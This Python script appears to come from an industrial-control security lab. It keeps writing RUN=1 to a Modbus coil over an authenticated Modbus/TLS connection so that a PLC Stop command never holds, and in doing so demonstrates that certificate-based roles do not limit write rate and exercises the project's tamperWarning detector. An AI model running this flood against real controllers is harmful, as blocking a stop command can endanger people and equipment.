#!/usr/bin/env python
"""Same attack as deny_stop.py — flood RUN=1 so Stop never sticks — but
run as a fully-authenticated Operator over the mbaps endpoint (:802)
instead of the plain, unprotected :502 server every other script here
targets.

This is the other half of mbaps_demo.py's point. That script showed
mutual TLS + roles stopping an uncredentialed attacker and a read-only
Viewer from writing at all. It does NOT stop this: an Operator who
legitimately holds a valid certificate, flooding RUN as fast as
deny_stop.py does. mbaps answers "who is writing", not "how often" —
every single write below lands and is accepted at the Modbus level.

What SHOULD catch this is tamperWarning (backend/src/softPlc.js,
ARCHITECTURE.md §6.2), which counts RUN writes per scan window
regardless of which port or identity they came in on, because both
:502 and :802 share the same underlying register state. Run this
script, then watch the HMI (http://localhost:5173) — the "Unusually
frequent RUN writes detected" banner should appear even though every
write here was made by a certificate-holding Operator, not an anonymous
attacker.

Requires ../backend/certs/*.{crt,key} (run
../backend/certs/generate-certs.sh once) and the backend started with
MODBUS_SECURITY_ENABLED=true.
"""

import argparse
import sys

from pymodbus.client import ModbusTlsClient
from pymodbus.exceptions import ModbusException

from common import RUN, UNIT_ID
from mbaps_demo import build_ssl_context


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=802)
    parser.add_argument("--certs-dir", default="../backend/certs")
    args = parser.parse_args()

    ctx = build_ssl_context(
        f"{args.certs_dir}/ca.crt",
        f"{args.certs_dir}/operator.crt",
        f"{args.certs_dir}/operator.key",
    )
    client = ModbusTlsClient(args.host, port=args.port, sslctx=ctx)
    if not client.connect():
        print(f"Unable to connect to {args.host}:{args.port}", file=sys.stderr)
        sys.exit(1)

    print(
        f"Flooding RUN=1 as an authenticated Operator on "
        f"{args.host}:{args.port} (Ctrl+C to stop)..."
    )
    print("Watch the HMI for the tamperWarning banner — mbaps alone can't stop this.")
    try:
        while True:
            client.write_coil(RUN, True, slave=UNIT_ID)
    except KeyboardInterrupt:
        pass
    except ModbusException as exc:
        print(f"\nConnection lost: {exc}", file=sys.stderr)
    finally:
        client.close()


if __name__ == "__main__":
    main()
